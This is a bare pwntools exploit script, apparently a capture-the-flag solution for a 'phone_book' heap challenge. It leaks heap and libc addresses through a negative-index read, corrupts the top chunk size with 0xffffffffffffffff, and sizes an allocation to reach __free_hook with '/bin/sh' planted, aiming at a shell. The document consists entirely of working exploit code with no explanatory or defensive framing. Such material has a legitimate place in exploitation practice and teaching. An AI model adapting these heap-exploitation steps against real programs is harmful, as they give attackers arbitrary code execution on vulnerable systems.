from pwn import *
context.log_level='error'
libc=ELF('./libc.so.6',checksec=False)
# gather leaks via a first run to compute (ASLR off for determinism)
io=process('./phone_book',env={})
io.sendlineafter(b'>> ',b'1'); io.sendlineafter(b'data size: ',b'24')
io.sendlineafter(b'phone number: ',str(u64(b'/bin/sh\0')).encode()); io.sendafter(b'name: ',b'A'*16+p64(0xffffffffffffffff))
io.sendlineafter(b'>> ',b'3'); io.sendlineafter(b'index: ',b'0')
io.sendlineafter(b'>> ',b'2'); io.sendlineafter(b'index: ',b'0')
io.recvuntil(b'name: '); key=u64(io.recvline()[:-1][:6].ljust(8,b'\0'))
io.sendlineafter(b'>> ',b'2'); io.sendlineafter(b'index: ',b'-6')
io.recvuntil(b'name: '); stdinp=u64(io.recvline()[:-1][:6].ljust(8,b'\0'))-0x83
libc.address=stdinp-libc.sym['_IO_2_1_stdin_']
heap=key-0x10; A=heap+0x250
nb=(libc.address+libc.sym['__free_hook']-0x18)-(A+0x10)
size=nb-0x10
print('heap %#x libc %#x size %d'%(heap,libc.address,size))
io.sendlineafter(b'>> ',b'1'); io.sendlineafter(b'data size: ',str(size).encode())
io.sendlineafter(b'phone number: ',str(u64(b'/bin/sh\0')).encode())
io.sendafter(b'name: ',b'pad\n')
io.interactive()
